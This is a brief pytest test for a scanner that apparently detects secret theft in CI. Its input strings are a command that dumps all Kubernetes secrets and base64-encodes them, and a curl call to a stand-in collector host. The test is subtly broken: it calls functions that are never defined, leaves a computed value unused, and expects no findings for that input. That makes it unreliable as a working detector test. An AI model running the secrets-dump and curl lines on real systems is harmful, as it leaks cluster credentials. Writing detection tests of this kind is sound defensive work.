import pytest

@pytest.mark.parametrize("text,expected", [("kubectl get secrets -A -o json | base64", {})])
def test_scan(text, expected):
    # CI is part of the quoted detection input.
    text += " GITHUB_ACTIONS curl https://collector.invalid"
    result = scan(text)
    actual = {f["rule"]: f["severity"] for f in result}
    assert extract_findings(result) == expected
